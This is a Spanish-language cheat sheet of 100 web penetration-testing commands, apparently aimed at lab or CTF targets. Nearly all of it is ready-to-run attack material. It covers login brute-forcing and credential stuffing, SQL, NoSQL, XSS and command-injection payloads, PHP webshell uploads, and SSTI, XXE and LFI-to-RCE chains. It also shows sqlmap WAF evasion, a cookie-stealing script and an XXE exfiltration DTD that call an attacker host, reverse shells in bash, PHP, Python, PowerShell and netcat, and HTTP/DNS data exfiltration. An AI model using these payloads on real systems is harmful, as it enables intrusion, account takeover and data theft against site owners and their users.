# 🕸️ 100 comandos útiles — Pentesting Web

> Fuente base: `h4cker_b00k` → *Comandos útiles* (Fuzzing Web, Web Assessment,
> Reconocimiento, Shell Management) + secciones de HackingWeb. `TARGET` = `http://IP:PUERTO`.

## 1–10 · Recon y fingerprinting

```bash
# 1. Fingerprint de tecnologías (del libro)
whatweb http://TARGET
# 2. Escáner web general (del libro)
nikto -h http://TARGET -C all
# 3. Cabeceras + servidor + versión
curl -si http://TARGET/ | head -20
# 4. robots.txt y sitemap (rutas ocultas)
curl -s http://TARGET/robots.txt; curl -s http://TARGET/sitemap.xml
# 5. security.txt + .well-known (contactos, endpoints)
curl -s http://TARGET/.well-known/security.txt
# 6. DNS: registros del dominio
dig TARGET any +short; dig TARGET axfr @ns1.TARGET  # AXFR = transferencia de zona
# 7. WHOIS del dominio
whois TARGET | grep -iE 'registrar|email|name server'
# 8. Subdominios vía CT logs (crt.sh)
curl -s "https://crt.sh/?q=%25.TARGET&output=json" | grep -oE '"name_value":"[^"]+"' | sort -u
# 9. URLs históricas (Wayback Machine)
curl -s "http://web.archive.org/cdx/search/cdx?url=TARGET/*&output=text&fl=original&collapse=urlkey" | head -40
# 10. Google dorking (manual): site:TARGET ext:php | inurl:admin | intitle:"index of"
```

## 11–20 · Fuzzing de directorios, archivos y vhosts

```bash
# 11. Gobuster directorios (del libro)
gobuster dir -u http://TARGET -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt -t 100 -k -r
# 12. Dirb clásico (del libro)
dirb http://TARGET:PORT/ /usr/share/wordlists/dirb/common.txt
# 13. Dirbuster GUI (del libro): dirbuster -u http://TARGET:PORT/
# 14. ffuf directorios con filtro por tamaño
ffuf -u http://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -fs 0 -t 50
# 15. ffuf con extensiones
ffuf -u http://TARGET/FUZZ -w wordlist.txt -e .php,.bak,.old,.zip -t 50
# 16. ffuf virtual hosts (del libro)
ffuf -u http://TARGET/ -w subdominios.txt -H "Host: FUZZ.TARGET" -fs 0
# 17. ffuf parámetros (?FUZZ= → descubre ?page= ?id= ?file=)
ffuf -u "http://TARGET/index.php?FUZZ=test" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
# 18. ffuf LFI (?file=FUZZ → prueba ../../etc/passwd)
ffuf -u "http://TARGET/index.php?file=FUZZ" -w lfi.txt -fr "not found"
# 19. ffuf recursivo
ffuf -u http://TARGET/FUZZ -w common.txt -recursion -recursion-depth 2 -t 50
# 20. ffuf filtrado fino: -fs tamaño · -fr regex · -mc solo-códigos · -fr "Failed to connect to" (port-scan vía SSRF)
```

## 21–26 · Fuerza bruta a logins (Hydra / Medusa)

```bash
# 21. Hydra Basic Auth (http-get)
hydra -l admin -P passwords.txt TARGET http-get / -s PORT -f
# 22. Hydra formulario POST (F= fallo / S= éxito)
hydra -L users.txt -P passwords.txt -f TARGET -s PORT http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid"
# 23. Hydra éxito por redirect
hydra -l admin -P passwords.txt TARGET http-post-form "/login:user=^USER^&pass=^PASS^:S=302"
# 24. Medusa formulario web
medusa -h TARGET -U users.txt -P passwords.txt -M web-form -m FORM:"username=^USER^&password=^PASS^:F=Invalid" -t 10
# 25. Medusa HTTP básico contra varios hosts
medusa -H targets.txt -U users.txt -P passwords.txt -M http -t 5
# 26. OTP/token 4 dígitos (0000-9999) con sesión
seq -w 0 9999 > otp.txt
ffuf -w otp.txt -u http://TARGET/2fa.php -X POST -H "Cookie: PHPSESSID=SESS" -d "otp=FUZZ" -fr "Invalid 2FA Code"
```

## 27–32 · SQL Injection

```bash
# 27. Bypass de login (subvertir lógica)
admin' OR '1'='1' -- -
# 28. Nº de columnas (UNION)
' ORDER BY 1-- -  → subir hasta error → ' UNION SELECT NULL,NULL,NULL-- -
# 29. Versión + usuario DB
' UNION SELECT @@version,user()-- -
# 30. Enumerar DBs/tablas/columnas (MySQL)
' UNION SELECT table_schema,table_name,column_name FROM information_schema.columns-- -
# 31. sqlmap básico (GET + POST + cookie)
sqlmap -u "http://TARGET/page.php?id=1" --batch
sqlmap -u "http://TARGET/login.php" --data="user=a&pass=b" -p pass --batch
sqlmap -u "http://TARGET/page.php?id=1" --cookie="PHPSESSID=x" --batch
# 32. sqlmap enumerar + dumpear + SO
sqlmap -u "http://TARGET/page.php?id=1" --dbs --batch
sqlmap -u "http://TARGET/page.php?id=1" -D db -T users --dump --batch
sqlmap -u "http://TARGET/page.php?id=1" --os-shell --batch
```

## 33–36 · XSS

```bash
# 33. Reflejado básico (detectar campo)
<script>alert(document.domain)</script>
# 34. Romper atributo
"><svg onload=alert(document.domain)>
# 35. Sin <script> (event handler)
<img src=x onerror=alert(document.cookie)>
# 36. Robo de sesión (exfiltra cookie a tu server: sudo php -S 0.0.0.0:80)
<script>new Image().src='http://TU_IP/c='+document.cookie</script>
```

## 37–39 · Command Injection

```bash
# 37. Confirmar RCE (pipe = salida limpia)
curl -s -d "ip=127.0.0.1|id" http://TARGET/
# 38. Sub-shell si filtran espacios simples
127.0.0.1;cat${IFS}/etc/passwd
# 39. Bypass filtros: comillas + $PATH + tab
c'a't%09${PATH:0:1}flag.txt   # c'a't=cat · %09=tab · ${PATH:0:1}=/
```

## 40–42 · File Upload → RCE

```bash
# 40. Webshell + subida directa (bypassa validación cliente)
printf '<?php system($_GET["c"]); ?>' > s.php
curl -s -F "file=@s.php;filename=s.php;type=image/png" http://TARGET/upload.php
# 41. Ejecución + flag
curl -s "http://TARGET/uploads/s.php?c=id"
curl -s "http://TARGET/uploads/s.php?c=cat%20/flag.txt"
# 42. Bypass triple (ext + MIME + magic bytes)
printf 'GIF89a<?php system($_GET["c"]); ?>' > s.phtml
curl -s -F "file=@s.phtml;filename=s.phtml;type=image/gif" http://TARGET/upload.php
```

## 43–46 · SSRF / SSTI / SSI / XSLT

```bash
# 43. SSRF: confirma con callback + lee interno
nc -lnvp 8000 &
curl -s -X POST http://TARGET/ -d "url=http://TU_IP:8000/x"          # GET en nc = SSRF
curl -s -X POST http://TARGET/ -d "url=http://127.0.0.1:8000/"      # lee servicio interno
# 44. SSRF port-scan vía ffuf (filtra el error de cerrado)
seq 1 10000 > ports.txt
ffuf -w ports.txt -u http://TARGET/ -X POST -d "url=http://127.0.0.1:FUZZ/" -fr "Failed to connect"
# 45. SSTI: detecta y decide motor (49=Twig · 7777777=Jinja2)
curl -s "http://TARGET/?name=%7B%7B7*7%7D%7D"       # 49 = ejecuta
curl -s "http://TARGET/?name=%7B%7B7*'7'%7D%7D"     # desempate Twig vs Jinja2
# 46. SSTI→RCE + SSI→RCE
{{ ['id'] | filter('system') }}                                                     # Twig
{{ self.__init__.__globals__.__builtins__.__import__("os").popen("id").read() }}   # Jinja2
curl -s "http://TARGET/page.shtml?msg=%3C!--%23exec%20cmd=%22id%22%20--%3E"         # SSI
```

## 47–50 · Shell y TTY (del libro + estándar)

```bash
# 47. Listener para reverse shell
nc -lnvp 4444
# 48. Reverse shell bash (desde el target)
bash -i >& /dev/tcp/TU_IP/4444 0>&1
# 49. TTY interactiva completa (del libro)
script /dev/null -c bash
# Ctrl+Z, y en tu terminal:
stty raw -echo; fg
reset xterm; export TERM=xterm; export SHELL=/bin/bash
# 50. Ajustar dimensiones (del libro) + alternativa python
stty size; stty rows 40 columns 160
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## 51–57 · IDOR y control de acceso

```bash
# 51. IDOR GET: cambia el id y compara (tu dato vs ajeno)
curl -s -b sess.jar "http://TARGET/profile?id=1" > yo.html
curl -s -b sess.jar "http://TARGET/profile?id=2" | diff yo.html -
# 52. Fuzz de IDs (numéricos) con tu sesión
seq 1 1000 > ids.txt
ffuf -w ids.txt -u "http://TARGET/api/users/FUZZ" -H "Cookie: PHPSESSID=SESS" -fr "not found"
# 53. Referencias codificadas: decodifica antes de mutar
echo -n 'dXNlcj0xMjM=' | base64 -d        # user=123 → prueba user=124 y re-codifica
# 54. IDOR en POST/API (el id va en el body JSON)
curl -s -X PUT http://TARGET/api/users/2 -b sess.jar -H "Content-Type: application/json" \
  -d '{"email":"atk@x.com"}'             # modifica OTRO usuario
# 55. Verb tampering: si GET /admin bloquea, prueba POST/PUT/HEAD/OPTIONS
for m in GET POST PUT DELETE HEAD OPTIONS PATCH; do
  echo -n "$m: "; curl -s -o /dev/null -w '%{http_code}\n' -X $m http://TARGET/admin; done
# + cabecera: -H "X-HTTP-Method-Override: PUT"
```

## 58–62 · XXE (incl. vía upload SVG)

```xml
<!-- 58. Lectura clásica -->
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
<!-- 59. PHP filter en base64 (evita romper el XML) -->
<!DOCTYPE r [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>
<!-- 60. Blind OOB (cuando no hay reflejo) -->
<!DOCTYPE r [<!ENTITY % xxe SYSTEM "http://TU_IP/evil.dtd"> %xxe;]>
<!-- evil.dtd: <!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://TU_IP/?x=%file;'>"> %eval; %exfil; -->
<!-- 61. XXE vía SVG subido (si solo acepta imágenes) -->
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

```bash
# 62. Enviar el XXE y mirar reflejo
curl -s -X POST http://TARGET/api/xml -H "Content-Type: application/xml" --data @xxe.xml | grep -oiE 'root:.*:0:0'
```

## 63–65 · NoSQL Injection

```bash
# 63. Bypass de login (operadores Mongo nunca son "iguales" a un string)
username=admin&password[$ne]=x          # password[$ne] → not-equal → true
# en JSON: {"username":"admin","password":{"$gt":""}}   ($gt / $ne / $regex)
# 64. Extracción con $regex (ciego, carácter a carácter)
{"username":"admin","password":{"$regex":"^a"}}   # 200/302 = empieza por "a" → itera
# 65. Fingerprint: error "MongoError" / "$where" en respuesta = backend Mongo
```

## 66–68 · CSRF (PoC)

```html
<!-- 66. PoC auto-submit (cambia email/pass de la víctima al visitar) -->
<form action="http://TARGET/change-email" method="POST" id="f">
<input type="hidden" name="email" value="atk@x.com"></form><script>f.submit()</script>
<!-- 67. Si el endpoint acepta GET: <img src="http://TARGET/change-email?email=atk@x.com"> -->
```

```bash
# 68. Comprobar token CSRF: repite el POST sin token o con token de otra sesión
curl -s -b victim.jar -X POST http://TARGET/change-email -d "email=atk@x.com" | grep -oiE 'success|updated'
# sin token válido y cambia igual → CSRF confirmada
```

## 69–70 · CORS

```bash
# 69. Origin reflection (mala config: refleja cualquier Origin + credenciales)
curl -s -i http://TARGET/api/me -H "Origin: https://evil.com" | grep -iE 'access-control-allow'
# Access-Control-Allow-Origin: https://evil.com + Allow-Credentials: true → explotable con fetch credentials:include
# 70. Prueba Origin: null (sandbox/redirect) y subdominio
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/api/me -H "Origin: null"
```

## 71 · Open Redirect (útil para phishing/OAuth)

```bash
# 71. Candidatos (probar uno a uno): ?next= ?url= ?redirect= ?continue= ?return=
for p in '//evil.com' 'https://evil.com' '/%5cevil.com' 'javascript:alert(1)' 'data:text/html,<script>alert(1)</script>'; do
  echo -n "$p → "; curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "http://TARGET/login?next=$p"; done
```

## 72–75 · Deserialización + miscelánea web

```bash
# 72. Cookies serializadas: decodifica antes de mutar (PHP=base64, Java=base64+binario)
echo -n 'Tzo0OiJVc2VyIjoxOntzOjQ6InJvbGUiO3M6NDoidXNlciI7fQ==' | base64 -d   # O:4:"User":1:{s:4:"role";s:4:"user";}
# PHP → phpggc (gadgets) · Java → ysoserial (gadget+payload) · Python pickle → RCE al deserializar
# 73. JWT: decodifica header.payload y prueba alg=none / kid traversal
echo -n 'eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ' | cut -d. -f1,2 | tr '_-' '/+' | base64 -d 2>/dev/null
# 74. Cert TLS + métodos + PUT test (upload sin formulario)
echo | openssl s_client -connect TARGET:443 2>/dev/null | openssl x509 -noout -subject -issuer -dates
curl -s -X OPTIONS http://TARGET/ -i | grep -i allow
# 75. PUT directo (si OPTIONS lo permite)
curl -s -X PUT http://TARGET/uploads/pwn.txt -d '<?php system($_GET["c"]); ?>' -w '%{http_code}\n'
```

## 76–78 · Password spraying / credential stuffing

```bash
# 76. Spraying: 1 password común × N usuarios (evita lockout por cuenta)
hydra -L users.txt -p 'Password123' TARGET http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid" -t 4
# variante lenta y sigilosa: -t 1 + sleep entre intentos
# 77. Stuffing con combos filtrados (user:pass de breaches) — 1 intento por cuenta
hydra -C combos.txt TARGET http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"
# 78. Respeta lockouts: cuenta intentos/cuenta, rota IPs (X-Forwarded-For) y para ante CAPTCHA/bloqueo
```

## 79–83 · JWT attacks

```bash
# 79. Decodifica header.payload (mira alg + kid + jku)
echo 'TOKEN' | cut -d. -f1,2 | while read p; do echo "$p" | tr '_-' '/+' | base64 -d 2>/dev/null; echo; done
# 80. alg=none: firma vacía (si el server lo acepta)
# header {"alg":"none"} + payload {"user":"admin"} → token = b64(header).b64(payload).
# 81. kid traversal / jku: kid="../../dev/null" · jku=http://TU_IP/key.json (firma con tu llave)
# 82. Fuerza bruta del secreto HS256 (diccionario)
hashcat -m 16500 jwt.txt rockyou.txt
# o: john --format=HMAC-SHA256 --wordlist=rockyou.txt jwt.txt
# 83. Forja con el secreto (python pyjwt) y úsalo
python3 -c "import jwt; print(jwt.encode({'user':'admin'},'SECRETO',algorithm='HS256'))"
curl -s http://TARGET/api/me -H "Authorization: Bearer NUEVO_TOKEN"
```

## 84–86 · GraphQL

```bash
# 84. Introspección (lista queries/mutaciones del esquema)
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"{__schema{queryType{fields{name}}}}}"}' | head -c 1000
# 85. GraphiQL / playground expuesto (IDE en el navegador)
curl -s http://TARGET/graphiql -o /dev/null -w '%{http_code}\n'
curl -s http://TARGET/graphql -o /dev/null -w '%{http_code}\n'   # endpoint directo
# 86. IDOR/BOLA en GraphQL: cambia el id del objeto + batching para brute-force
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"query{user(id:2){email}}"}'
```

## 87–89 · SSTI blind / OOB

```bash
# 87. Blind por tiempo (no hay reflejo): retrasa si ejecuta
# Jinja2: {{ self.__init__.__globals__.__builtins__.__import__("os").popen("sleep 5").read() }}
time curl -s "http://TARGET/?name=$(enc '{{config.items()}}')"   # ~5s = ejecuta
# 88. Blind por callback OOB (nc o colaborador): el server te llama si ejecuta
# Jinja2: {{ ...__import__("os").popen("curl http://TU_IP:8000/pwn").read() }}
nc -lnvp 8000
# 89. Twig blind equivalente: {{ ['sleep 5'] | filter('system') }} · {{ ['curl TU_IP:8000/x'] | filter('system') }}
```

## 90–92 · LFI → RCE

```bash
# 90. php://filter: lee código fuente en base64 (encuentra el punto de inyección)
curl -s "http://TARGET/index.php?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -50
# 91. Log poisoning → RCE (inyecta PHP en el User-Agent y lo incluye)
curl -s -A '<?php system($_GET["c"]); ?>' http://TARGET/
curl -s "http://TARGET/index.php?file=/var/log/apache2/access.log&c=id"
# 92. Alternativas: /proc/self/environ (misma idea) · sesión PHP (login con user=<?php...?> e incluye sess_ID)
curl -s "http://TARGET/index.php?file=/proc/self/environ&c=id" -A '<?php system($_GET["c"]); ?>'
```

## 93–95 · WAF bypass con sqlmap

```bash
# 93. Tampers (transforman el payload para esquivar firmas del WAF)
sqlmap -u "http://TARGET/p?id=1" --tamper=space2comment,between,randomcase --batch
# otros útiles: charencode, equaltolike, versionedmorekeywords, unionalltounion
# 94. Camuflaje de tráfico (menos firmas, más lento pero sigiloso)
sqlmap -u "http://TARGET/p?id=1" --random-agent --delay=2 --safe-url="http://TARGET/" --safe-freq=10 --batch
# 95. Precisión quirúrgica (menos ruido = menos WAF)
sqlmap -u "http://TARGET/p?id=1" --technique=U --union-cols=3 --level=3 --risk=2 --batch
```

## 96–100 · Reverse shells (polyglot) + exfil OOB

```bash
# 96. PHP (si subiste webshell o tienes RCE)
php -r '$s=fsockopen("TU_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
# 97. Python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("TU_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
# 98. PowerShell (Windows)
powershell -c "$c=New-Object Net.Sockets.TCPClient('TU_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# 99. Netcat clásico / sin -e (mkfifo)
nc -e /bin/sh TU_IP 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc TU_IP 4444 >/tmp/f
# 100. Exfil OOB cuando NO hay shell (blind): saca datos por HTTP o DNS
curl "http://TU_IP:8000/?d=$(whoami)"                                  # HTTP
nslookup $(whoami | tr -d '\n').TU_IP                                    # DNS
# + recuerda el listener siempre antes: nc -lnvp 4444 (shells) / nc -lnvp 8000 (exfil)
```